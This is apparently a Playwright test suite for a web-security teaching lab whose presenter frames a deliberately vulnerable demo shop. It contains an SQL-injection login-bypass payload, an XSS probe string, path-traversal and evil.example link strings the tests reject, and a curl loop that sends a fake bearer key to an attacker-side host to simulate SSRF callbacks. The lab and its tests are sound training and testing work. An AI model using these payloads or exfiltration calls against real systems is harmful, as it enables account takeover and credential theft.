import { expect, test } from "@playwright/test";
import type { Page } from "@playwright/test";
import { ORIGINS, compose, inAttacker, resetA10, waitHealthy } from "../stack/helpers.ts";
import { copyFigure } from "../../presenter/src/content/guide.ts";
import { loadCatalog } from "../../presenter/src/content/load.ts";
import { openMailboxInVictim } from "./mailbox.ts";
import { LAYOUTS, useLayout } from "./victim-cases.ts";

const PAGE = "/v/sqli-auth-bypass";
const PAYLOAD = "admin' -- -";

async function login(page: Page, username: string): Promise<void> {
  const frame = page.frameLocator("iframe[data-victim]");
  await frame.locator("input[name=customer]").fill(username);
  await frame.locator("input[name=secret]").fill("x");
  await frame.locator("form button, form input[type=submit]").first().click();
}

test.describe("variant page", () => {
  test("steps, attack, trace and mode switch", async ({ page }) => {
    await page.goto(PAGE);
    await expect(page.locator("article[data-deck]")).toBeVisible();
    await page.keyboard.press("ArrowRight");
    await expect(page).toHaveURL(/step=2/);
    await expect(page.locator("iframe[data-victim]")).toHaveAttribute("src", `${ORIGINS.shop}/v/sqli-auth-bypass/vulnerable/login`);
    await expect(page.locator("iframe[data-terminal]")).toHaveAttribute("src", new RegExp(`^${ORIGINS.terminal}/`));

    await expect(page.locator("[data-victim-address]")).toHaveText(`${ORIGINS.shop}/v/sqli-auth-bypass/vulnerable/login`);
    await login(page, PAYLOAD);
    // A real redirect into the back office, and the address bar follows the frame.
    await expect(page.frameLocator("iframe[data-victim]").locator(".greeting")).toHaveText("Welcome back, admin");
    await expect(page.locator("[data-victim-address]")).toHaveText(`${ORIGINS.shop}/v/sqli-auth-bypass/vulnerable/admin`);
    await expect(page.locator("ol[data-trace]")).toContainText(PAYLOAD);
    // Back to the form for the next attempts.
    await page.frameLocator("iframe[data-victim]").getByRole("button", { name: "Sign out" }).click();
    await expect(page.locator("[data-victim-address]")).toHaveText(`${ORIGINS.shop}/v/sqli-auth-bypass/vulnerable/login`);

    // Hostile text must stay text: no element is created inside the trace strip.
    await login(page, "<img src=x onerror=alert(1)>");
    await expect(page.locator("ol[data-trace]")).toContainText("<img src=x onerror=alert(1)>");
    await expect(page.locator("ol[data-trace] img")).toHaveCount(0);

    // Keys typed inside the cross-origin frame never reach the presenter, so click back into the deck first.
    await page.locator(".deck-title").click();
    await page.keyboard.press("3");
    await expect(page.locator("iframe[data-victim]")).toHaveAttribute("src", /\/fixed\//);
    await expect(page.locator("[data-switch] [data-mode=fixed]")).toHaveAttribute("aria-current", "true");
    await expect(page.locator("[data-victim-address]")).toHaveText(`${ORIGINS.shop}/v/sqli-auth-bypass/fixed/login`);
    await login(page, PAYLOAD);
    await expect(page.frameLocator("iframe[data-victim]").locator("body")).toContainText("Invalid username or password.");
  });

  test("a fetch row shows the server-side request badge, a sql row does not", async ({ page }) => {
    await page.goto(PAGE);
    await page.keyboard.press("ArrowRight");
    await expect(page).toHaveURL(/step=2/);
    const post = async (kind: string, detail: string): Promise<void> => {
      const event = JSON.stringify({ service: "shop", variant: "sqli-auth-bypass", mode: "vulnerable", kind, detail, at: Date.now() });
      const r = await compose("exec", "-T", "shop", "node", "-e", `fetch(process.env.TRACE_ENDPOINT,{method:"POST",headers:{"content-type":"application/json"},body:${JSON.stringify(event)}}).then(r=>{if(r.status!==204)process.exit(1)},()=>process.exit(1))`);
      expect(r.code, r.stdout + r.stderr).toBe(0);
    };
    const id = crypto.randomUUID();
    await post("fetch", `fetch worker → 10.69.0.20:80 (backend): curl GET http://admin.nordvik.internal/ → 200 text/html, 2.1 KB, 4 ms ${id}`);
    await post("sql", `SELECT 1 /* ${id} */`);
    const trace = page.locator("ol[data-trace]");
    const fetchRow = trace.locator("li.trace-row", { hasText: `curl GET http://admin.nordvik.internal/ → 200 text/html, 2.1 KB, 4 ms ${id}` });
    const sqlRow = trace.locator("li.trace-row", { hasText: `SELECT 1 /* ${id} */` });
    await expect(fetchRow).toHaveCount(1);
    await expect(sqlRow).toHaveCount(1);
    await expect(fetchRow.locator(".trace-badge")).toHaveText("server-side request");
    await expect(sqlRow.locator(".trace-badge")).toHaveCount(0);
    // The badge sits between the mode and the detail.
    const order = await fetchRow.locator("> *").evaluateAll((els) => els.map((e) => e.className));
    expect(order).toEqual(["trace-time", "trace-kind", "trace-mode", "trace-badge", "trace-detail"]);
  });

  test("the Victim pane is a bright window next to the black terminal, in dark mode too", async ({ page }) => {
    await page.emulateMedia({ colorScheme: "dark" });
    await page.goto(`${PAGE}?step=2`);
    const bg = (sel: string) => page.locator(sel).evaluate((el) => getComputedStyle(el).backgroundColor);
    expect(await bg(".pane-victim")).toBe("rgb(255, 255, 255)");
    expect(await bg(".pane-victim .pane-head .switch")).not.toMatch(/^rgb\((\d|[1-9]\d|1[0-4]\d), /); // not a dark control
    expect(await page.frameLocator("iframe[data-victim]").locator("body").evaluate((el) => getComputedStyle(el).backgroundColor)).toBe("rgb(255, 255, 255)");
    expect(await page.frameLocator("iframe[data-victim]").locator("html").evaluate((el) => getComputedStyle(el).colorScheme)).toBe("light");
  });

  for (const [width, height] of [[1280, 800], [1920, 950]] as const) for (const layout of LAYOUTS) test(`every page of the demo fits the Victim pane at ${width}×${height}${layout.name}, with nothing to scroll`, async ({ page }) => {
    await page.setViewportSize({ width, height });
    await useLayout(page, layout.projector);
    await page.goto(`${PAGE}?step=2`);
    // The panel is sticky: scroll it fully into view, as the presenter does on the Demo step.
    await page.evaluate(() => window.scrollTo(0, document.querySelector(".victim-panel")!.getBoundingClientRect().top + window.scrollY - 16));
    const frame = page.frameLocator("iframe[data-victim]");
    const overflow = () => frame.locator("html").evaluate((el) => el.scrollHeight - el.clientHeight);
    // Each page is recognised by something only it has: the bar alone changes as soon as src does.
    const marker: Record<string, () => ReturnType<typeof frame.locator>> = {
      "admin/orders": () => frame.locator('.tabs a[aria-current="page"]', { hasText: "Orders" }),
      "admin/customers": () => frame.locator('.tabs a[aria-current="page"]', { hasText: "Customers" }),
      "": () => frame.locator("h1", { hasText: "Winter favourites" }),
    };
    const visit = async (path: string) => {
      const url = `${ORIGINS.shop}/v/sqli-auth-bypass/vulnerable/${path}`;
      await page.locator("iframe[data-victim]").evaluate((f, src) => ((f as HTMLIFrameElement).src = src), url);
      await marker[path]!().waitFor();
      await expect(page.locator("[data-victim-address]")).toHaveText(url);
    };
    await frame.locator("input[name=customer]").waitFor();
    expect(await overflow(), "sign in").toBeLessThanOrEqual(0);
    await login(page, PAYLOAD);
    await expect(frame.locator(".greeting")).toHaveText("Welcome back, admin");
    expect(await overflow(), "dashboard").toBeLessThanOrEqual(0);
    for (const path of ["admin/orders", "admin/customers", ""]) {
      await visit(path);
      expect(await overflow(), path || "shop").toBeLessThanOrEqual(0);
    }
    await frame.getByRole("link", { name: "My account" }).click();
    await expect(frame.locator("h1")).toHaveText("Welcome back, admin");
    expect(await overflow(), "account").toBeLessThanOrEqual(0);
  });

  test("either pane can be hidden; the other takes the room, and the choice is remembered", async ({ page }) => {
    await page.setViewportSize({ width: 1920, height: 950 });
    await page.goto(`${PAGE}?step=2`);
    await page.evaluate(() => window.scrollTo(0, document.querySelector(".victim-panel")!.getBoundingClientRect().top + window.scrollY - 16));
    const height = (sel: string) => page.locator(sel).evaluate((el) => el.getBoundingClientRect().height);
    const victimBoth = await height(".victim-frame");
    const terminalBoth = await height(".terminal-frame");

    await page.getByRole("button", { name: "Attacker only" }).click();
    await expect(page.locator(".victim-frame")).toBeHidden();
    // The Victim pane's head stays, so the live mode is still in view.
    await expect(page.locator("[data-switch]")).toBeVisible();
    await expect(page.getByRole("button", { name: "Attacker only" })).toHaveAttribute("aria-pressed", "true");
    const terminalAlone = await height(".terminal-frame");
    expect(terminalAlone).toBeGreaterThan(terminalBoth + 100);
    // The terminal fills its pane: no empty band below the frame.
    expect(await page.locator(".terminal-frame iframe").evaluate((el) => el.getBoundingClientRect().height)).toBeGreaterThanOrEqual(terminalAlone - 1);

    await page.getByRole("button", { name: "Victim only" }).click();
    await expect(page.locator(".pane-attacker")).toBeHidden();
    await expect(page.locator(".pane-victim")).toBeVisible();
    expect(await height(".victim-frame")).toBeGreaterThan(victimBoth + 100);
    // Hidden, the terminal is disconnected, so it can't shrink the shared shell for other tabs.
    await expect(page.locator("iframe[data-terminal]")).toHaveAttribute("src", "about:blank");

    await page.reload();
    await expect(page.locator(".pane-attacker")).toBeHidden();
    await expect(page.locator("iframe[data-terminal]")).toHaveAttribute("src", "about:blank");
    // Send types into the terminal, so it brings the Attacker pane (and its connection) back.
    await page.locator("article[data-deck] figure.cmd button[data-send]").first().click();
    await expect(page.locator(".pane-attacker")).toBeVisible();
    await expect(page.getByRole("button", { name: "Both" })).toHaveAttribute("aria-pressed", "true");
    await expect(page.locator("iframe[data-terminal]")).toHaveAttribute("src", new RegExp(`^${ORIGINS.terminal}/`));
    await compose("exec", "-T", "attacker", "tmux", "send-keys", "-t", "=attack:", "C-u");
  });

  test("the shop's password field shows dots from a font, though it is not type=password", async ({ page }) => {
    await page.goto(`${PAGE}?step=2`);
    const field = page.frameLocator("iframe[data-victim]").locator("input[name=secret]");
    await expect(field).toHaveAttribute("type", "text");
    expect(await field.evaluate((el) => getComputedStyle(el).fontFamily)).toContain("Nordvik Dots");
    expect(await field.evaluate((el) => getComputedStyle(el).getPropertyValue("-webkit-text-security"))).toBe("none");
  });

  test("a forged location message from the page itself does not change the address bar", async ({ page }) => {
    await page.goto(`${PAGE}?step=2`);
    const bar = page.locator("[data-victim-address]");
    await expect(bar).toHaveText(`${ORIGINS.shop}/v/sqli-auth-bypass/vulnerable/login`);
    await page.evaluate((shop) => window.postMessage({ type: "nordvik:location", href: `${shop}/v/forged` }, "*"), ORIGINS.shop);
    await page.waitForTimeout(300);
    await expect(bar).toHaveText(`${ORIGINS.shop}/v/sqli-auth-bypass/vulnerable/login`);
  });

  test("copy puts the exact command on the clipboard", async ({ page, context }) => {
    await context.grantPermissions(["clipboard-read", "clipboard-write"], { origin: new URL(ORIGINS.presenter).origin });
    await page.goto(`${PAGE}?step=2`);
    const fig = page.locator("article[data-deck] figure.cmd").first();
    const expected = (await fig.locator("code").textContent())!.replace(/\n+$/, "");
    expect(expected).toBe(PAYLOAD);
    await fig.locator("button[data-copy]").click();
    await expect(fig.locator("button[data-copy]")).toHaveText("Copied");
    expect(await page.evaluate(() => navigator.clipboard.readText())).toBe(expected);
  });

  // No lesson on the running stack has a victim-link yet, so the test adds one to the real Demo step,
  // with the markup the server renders (content-render.test.ts pins that markup).
  test("Open in Victim loads the crafted link in the current mode, refuses links that leave it, and Copy copies the URL", async ({ page, context }) => {
    await context.grantPermissions(["clipboard-read", "clipboard-write"], { origin: new URL(ORIGINS.presenter).origin });
    await page.goto(`${PAGE}?step=2&mode=naive`);
    await page.getByRole("button", { name: "Attacker only" }).click();
    const addLink = (text: string) =>
      page.locator("article[data-deck] .prose").evaluate((prose, t) => {
        const fig = document.createElement("figure");
        fig.className = "cmd";
        fig.dataset["where"] = "victim-link";
        fig.dataset["test"] = t;
        const pre = document.createElement("pre");
        const code = document.createElement("code");
        code.textContent = `${t}\n`;
        pre.append(code);
        const cap = document.createElement("figcaption");
        for (const [attr, label] of [["data-copy", "Copy"], ["data-open-victim", "Open in Victim"]] as const) {
          const b = document.createElement("button");
          b.type = "button";
          b.setAttribute(attr, "");
          b.textContent = label;
          cap.append(b);
        }
        fig.append(pre, cap);
        prose.prepend(fig);
      }, text);
    const link = "login?next=<b>x</b>";
    const url = `${ORIGINS.shop}/v/sqli-auth-bypass/naive/login?next=%3Cb%3Ex%3C/b%3E`;
    await addLink(link);
    const fig = page.locator(`figure[data-test="${link}"]`);
    await fig.locator("button[data-open-victim]").click();
    const frame = page.locator("iframe[data-victim]");
    await expect(frame).toHaveAttribute("src", url);
    await expect(page.locator(".victim-frame")).toBeVisible(); // "Attacker only" gave way
    await expect(page.locator("#victim-title")).toBeFocused();
    await expect(page.frameLocator("iframe[data-victim]").locator("input[name=customer]")).toBeVisible();
    await expect(page.locator("[data-victim-address]")).toHaveText(url);

    await fig.locator("button[data-copy]").click();
    await expect(fig.locator("button[data-copy]")).toHaveText("Copied");
    expect(await page.evaluate(() => navigator.clipboard.readText())).toBe(url);

    // The mode switch moves the base: the same link now opens under /fixed/.
    await page.locator("[data-switch] [data-mode=fixed]").click();
    await fig.locator("button[data-open-victim]").click();
    await expect(frame).toHaveAttribute("src", url.replace("/naive/", "/fixed/"));

    for (const bad of ["//evil.example/x", "../../other-lesson/fixed/login", "%2e%2e/vulnerable/login"]) {
      await addLink(bad);
      const b = page.locator(`figure[data-test="${bad}"] button[data-open-victim]`);
      await b.click();
      await expect(b).toHaveText("Not opened: that link leaves the lesson's pages");
      await expect(frame).toHaveAttribute("src", url.replace("/naive/", "/fixed/"));
    }
  });

  // No lesson on the running stack has an attacker-web fence yet, so the test adds one (csrf/einvoice)
  // with the markup the server renders (content-render.test.ts pins that markup).
  test("Open in Victim on an attacker-web fence loads the attacker's page, the bar follows it, and Copy copies its URL", async ({ page, context }) => {
    await context.grantPermissions(["clipboard-read", "clipboard-write"], { origin: new URL(ORIGINS.presenter).origin });
    await page.goto(`${PAGE}?step=2&mode=naive`);
    await page.getByRole("button", { name: "Attacker only" }).click();
    const addPage = (text: string) =>
      page.locator("article[data-deck] .prose").evaluate((prose, t) => {
        const fig = document.createElement("figure");
        fig.className = "cmd";
        fig.dataset["where"] = "attacker-web";
        fig.dataset["test"] = t;
        const pre = document.createElement("pre");
        const code = document.createElement("code");
        code.textContent = `${t}\n`;
        pre.append(code);
        const cap = document.createElement("figcaption");
        for (const [attr, label] of [["data-copy", "Copy"], ["data-open-attacker", "Open in Victim"]] as const) {
          const b = document.createElement("button");
          b.type = "button";
          b.setAttribute(attr, "");
          b.textContent = label;
          cap.append(b);
        }
        fig.append(pre, cap);
        prose.prepend(fig);
      }, text);
    const url = `${ORIGINS.collector}/csrf/einvoice/naive`;
    await addPage("csrf/einvoice");
    const fig = page.locator(`figure[data-test="csrf/einvoice"]`);
    await fig.locator("button[data-open-attacker]").click();
    const frame = page.locator("iframe[data-victim]");
    await expect(frame).toHaveAttribute("src", url);
    await expect(page.locator(".victim-frame")).toBeVisible(); // "Attacker only" gave way
    await expect(page.locator("#victim-title")).toBeFocused();
    await expect(page.frameLocator("iframe[data-victim]").locator("h1")).toContainText("Nordvik Outlet");
    await expect(page.locator("[data-victim-address]")).toHaveText(url);

    await fig.locator("button[data-copy]").click();
    await expect(fig.locator("button[data-copy]")).toHaveText("Copied");
    expect(await page.evaluate(() => navigator.clipboard.readText())).toBe(url);

    // The mode switch moves it: the same fence now opens the page for Fixed.
    await page.locator("[data-switch] [data-mode=fixed]").click();
    await fig.locator("button[data-open-attacker]").click();
    await expect(frame).toHaveAttribute("src", url.replace("/naive", "/fixed"));
    await expect(page.locator("[data-victim-address]")).toHaveText(url.replace("/naive", "/fixed"));

    for (const bad of ["../log.txt", "csrf/einvoice?x=//evil.example", "loot/x"]) {
      await addPage(bad);
      const b = page.locator(`figure[data-test="${bad}"] button[data-open-attacker]`);
      await b.click();
      await expect(b).toHaveText("Not opened: that isn't one of the attacker's pages");
      await expect(frame).toHaveAttribute("src", url.replace("/naive", "/fixed"));
    }
  });

  test("the presenter frames only the collector's attacker pages, never its loot page", async ({ page }) => {
    await page.goto(`${PAGE}?step=2`);
    const blocked = page.evaluate(
      () =>
        new Promise<string>((resolve) => {
          document.addEventListener("securitypolicyviolation", (e) => resolve(`${e.effectiveDirective} ${e.blockedURI}`), { once: true });
        }),
    );
    await page.locator("iframe[data-victim]").evaluate((f, src) => ((f as HTMLIFrameElement).src = src), `${ORIGINS.collector}/`);
    // The report names only the origin of a cross-origin URL it blocked.
    expect(await blocked).toBe(`frame-src ${ORIGINS.collector}`);
    await expect(page.frameLocator("iframe[data-victim]").locator("pre, p")).toHaveCount(0);
  });

  test("copy falls back to selecting the text when the clipboard is refused", async ({ page }) => {
    // Headless Chromium may still allow writeText, so this one test makes it reject to force the fallback.
    await page.addInitScript(() => {
      Object.defineProperty(navigator, "clipboard", {
        configurable: true,
        value: { writeText: () => Promise.reject(new DOMException("denied", "NotAllowedError")) },
      });
    });
    await page.goto(`${PAGE}?step=2`);
    const fig = page.locator("article[data-deck] figure.cmd").first();
    const expected = (await fig.locator("code").textContent())!.replace(/\n+$/, "");
    await fig.locator("button[data-copy]").click();
    const mac = await page.evaluate(() => /Mac|iPhone|iPad|iPod/.test(navigator.platform));
    await expect(fig.locator("button[data-copy]")).toHaveText(mac ? "Press ⌘C" : "Press Ctrl+C");
    expect(await page.evaluate(() => window.getSelection()?.toString().replace(/\n+$/, ""))).toBe(expected);
  });

  test("reset confirms, shows progress, then done; a second press says already resetting; the trace is cleared", async ({ page }) => {
    await page.goto(`${PAGE}?step=2`);
    const status = page.locator("[data-reset-status]");
    const dialog = page.locator("[data-reset-confirm]");
    const trace = page.locator("ol[data-trace]");
    await login(page, PAYLOAD);
    await expect(trace).toContainText(PAYLOAD);

    await page.locator("button[data-reset]").click();
    await expect(dialog).toBeVisible();
    await expect(dialog).toHaveAttribute("role", "alertdialog");
    await page.keyboard.press("Escape");
    await expect(dialog).toBeHidden();
    await page.locator("button[data-reset]").click();
    await dialog.locator("[data-reset-cancel]").click();
    await expect(dialog).toBeHidden();

    await page.locator("button[data-reset]").click();
    await dialog.locator("[data-reset-yes]").click();
    await expect(status).toHaveAttribute("data-state", "running");
    await page.locator("button[data-reset]").click(); // second press while it runs: straight to the server
    await expect(status).toContainText("Already resetting");
    await expect(status).toHaveAttribute("data-state", "done", { timeout: 55_000 });
    await expect(page.locator("iframe[data-victim]")).toBeVisible();
    // The lab is back to its start, and so is the trace: on this page and after a reload.
    await expect(trace.locator("li")).toHaveCount(0);
    await expect(page.locator("[data-trace-empty]")).toBeVisible();
    await page.reload();
    await expect(page.locator("iframe[data-victim]")).toBeVisible();
    await page.waitForTimeout(1000); // the stream replays its history right after it opens
    await expect(trace.locator("li")).toHaveCount(0);
  });

  test("reset on a page whose target was down reloads it, so the Victim pane shows the running target", async ({ page }) => {
    test.setTimeout(120_000);
    expect((await compose("stop", "shop")).code).toBe(0);
    try {
      await page.goto(`${PAGE}?step=2`);
      await expect(page.locator(".victim-frame")).toContainText("The shop isn't running.");
      await page.locator("button[data-reset]").click();
      await page.locator("[data-reset-confirm] [data-reset-yes]").click();
      await expect(page.locator("iframe[data-victim]")).toBeVisible({ timeout: 90_000 });
    } finally {
      await compose("start", "shop");
      await waitHealthy("shop", 90_000);
    }
  });

  test("Reset dispatches presenter:reset with its state: done after a reset, cancelled on Cancel and Escape", async ({ page }) => {
    test.setTimeout(120_000);
    await page.goto(`${PAGE}?step=2`);
    await page.evaluate(() => {
      (window as unknown as { resets: string[] }).resets = [];
      document.addEventListener("presenter:reset", (e) => (window as unknown as { resets: string[] }).resets.push((e as CustomEvent<{ state: string }>).detail.state));
    });
    const resets = () => page.evaluate(() => (window as unknown as { resets: string[] }).resets);
    await page.locator("[data-reset]").click();
    await page.locator("[data-reset-cancel]").click();
    await expect.poll(resets).toEqual(["cancelled"]);
    await page.locator("[data-reset]").click();
    await page.keyboard.press("Escape");
    await expect.poll(resets).toEqual(["cancelled", "cancelled"]);
    await page.locator("[data-reset]").click();
    await page.locator("[data-reset-yes]").click();
    await expect.poll(resets, { timeout: 90_000 }).toEqual(["cancelled", "cancelled", "done"]);
  });
});

// C on the Demo step copies the lesson's payload: the fence `copy:` names, else the first victim fence
// (content/guide.ts, copyFigure), never a sign-in name typed before it.
const LESSONS = (await loadCatalog(new URL("../../content", import.meta.url).pathname, { collector: new URL(ORIGINS.collector).host })).flatMap((c) => c.variants);

test("C on the Demo copies each lesson's payload fence", async ({ page, context }) => {
  test.setTimeout(240_000);
  await context.grantPermissions(["clipboard-read", "clipboard-write"], { origin: new URL(ORIGINS.presenter).origin });
  const lessons = LESSONS.filter((v) => copyFigure(v) !== undefined);
  expect(lessons.map((v) => v.meta.id)).toEqual(expect.arrayContaining(["nosqli-login-bypass", "xss-stored", "xss-filter-bypass"]));
  for (const v of lessons) {
    await page.goto(`/v/${v.meta.id}?step=2`);
    await page.evaluate(() => navigator.clipboard.writeText(""));
    await page.locator("body").press("c");
    await expect.poll(() => page.evaluate(() => navigator.clipboard.readText()), { message: v.meta.id }).toBe(v.guide[copyFigure(v)!]!.text);
  }
});

for (const [width, height] of [[1280, 800], [1920, 950]] as const) {
  test(`a victim-mail fence opens the mailbox in the Victim pane, signs in with a victim fence, the inbox shows a mail the portal sent, the address bar shows the mail URL, and the page fits at ${width}×${height}`, async ({ page }) => {
    await openMailboxInVictim(page, { width, height });
  });
}

// D2: the out-of-band callbacks page. Anna's import in the Victim pane makes the fetch worker call the
// attacker; an attacker-web fence `loot/oob` (added here with the markup the server renders, as above)
// then opens the collector's callbacks of the mode in the Victim pane. 19 callbacks shaped like the
// lesson's own (its path, the worker's curl User-Agent, the Ledgerly key) sent first fill the page to
// its 20 rows: readable (12 px or more), never sideways, the newest row in view.
const BLIND_FENCES = LESSONS.find((v) => v.meta.id === "ssrf-blind-callback")!;
for (const [width, height] of [[1280, 800], [1920, 950]] as const) for (const layout of LAYOUTS) {
  test(`Open in Victim on loot/oob shows the callback the import just sent, and fits at ${width}×${height}${layout.name}`, async ({ page }) => {
    test.setTimeout(120_000);
    await resetA10();
    const seed = await inAttacker([`for i in $(seq 10 28); do curl -s -m 5 -o /dev/null -H 'Authorization: Bearer DEMO-LEDGERLY-API-KEY-NOT-REAL' http://198.51.100.20:8000/oob/vulnerable/NV-2026-00$i.pdf; done`]); // secret-scan:allow (the lesson's fake key)
    expect(seed.code, seed.stderr).toBe(0);
    const victim = BLIND_FENCES.guide.filter((s) => s.where === "victim").map((s) => s.text);
    const [user, secret, source] = victim;
    expect(source).toBe("http://198.51.100.20:8000/oob/vulnerable/NV-2026-0042.pdf");
    await page.setViewportSize({ width, height });
    await useLayout(page, layout.projector);
    await page.goto("/v/ssrf-blind-callback?step=2");
    await page.evaluate(() => window.scrollTo(0, document.querySelector(".victim-panel")!.getBoundingClientRect().top + window.scrollY - 16));
    const frame = page.frameLocator("iframe[data-victim]");
    await frame.locator("input[name=customer]").fill(user!);
    await frame.locator("input[name=secret]").fill(secret!);
    await frame.locator("button[type=submit]").click();
    await expect(frame.locator("h1")).toContainText("Import a supplier invoice");
    await frame.locator("input[name=source]").fill(source!);
    await frame.locator("button[type=submit]").click();
    await expect(frame.locator("p.notice")).toHaveText("Thanks. We will import the invoice in a few minutes.");

    await page.locator("article[data-deck] .prose").first().evaluate((prose) => {
      const fig = document.createElement("figure");
      fig.className = "cmd";
      fig.dataset["where"] = "attacker-web";
      fig.dataset["test"] = "loot/oob";
      const pre = document.createElement("pre");
      const code = document.createElement("code");
      code.textContent = "loot/oob\n";
      pre.append(code);
      const cap = document.createElement("figcaption");
      const b = document.createElement("button");
      b.type = "button";
      b.setAttribute("data-open-attacker", "");
      b.textContent = "Open in Victim";
      cap.append(b);
      fig.append(pre, cap);
      prose.prepend(fig);
    });
    const url = `${ORIGINS.collector}/loot/oob/vulnerable`;
    // The worker's job runs after the answer: the page refreshes every 3 s, so the line shows up on its own.
    await page.locator('figure[data-test="loot/oob"] button[data-open-attacker]').click();
    await expect(page.locator("iframe[data-victim]")).toHaveAttribute("src", url);
    const first = frame.locator("tbody tr").first();
    await expect(first.locator("td").nth(2)).toHaveText("/oob/vulnerable/NV-2026-0042.pdf", { timeout: 20_000 });
    await expect(first.locator("td").nth(3)).toHaveText("198.51.100.10");
    await expect(first.locator("td mark")).toHaveText("Bearer DEMO-LEDGERLY-API-KEY-NOT-REAL"); // secret-scan:allow (the lesson's fake key)
    await expect(frame.locator("tbody tr")).toHaveCount(20);
    await expect(frame.locator("h1")).toHaveText("Callbacks · vulnerable");
    await expect(page.locator("[data-victim-address]")).toHaveText(url);
    // A light page, like the targets.
    expect(await frame.locator("body").evaluate((el) => getComputedStyle(el).backgroundColor)).toBe("rgb(255, 255, 255)");
    // Readable, never sideways: a font of at least 12 px, no horizontal overflow. The page may scroll down
    // (the head row stays), and the newest callback is in view.
    const look = await frame.locator("html").evaluate((el) => {
      const td = document.querySelector("tbody td")!;
      const ua = document.querySelector<HTMLElement>("tbody td.ua")!;
      const row = document.querySelector("tbody tr")!.getBoundingClientRect();
      return {
        across: el.scrollWidth - el.clientWidth,
        font: parseFloat(getComputedStyle(td).fontSize),
        newestInView: row.top >= 0 && row.bottom <= el.clientHeight,
        sticky: getComputedStyle(document.querySelector("thead th")!).position,
        uaOneLine: getComputedStyle(ua).whiteSpace === "nowrap" && getComputedStyle(ua).textOverflow === "ellipsis" && ua.title === ua.textContent,
      };
    });
    expect(look.across, "no sideways scroll").toBeLessThanOrEqual(0);
    expect(look.font, "font size").toBeGreaterThanOrEqual(12);
    expect(look.newestInView, "the newest callback is in view").toBe(true);
    expect(look.sticky, "the head row stays when the page scrolls").toBe("sticky");
    expect(look.uaOneLine, "User-Agent on one line, the full value in its title").toBe(true);
    await expect(frame.locator("header p")).toHaveText("20 callbacks to /oob/vulnerable/ · newest first");
    await resetA10();
  });
}
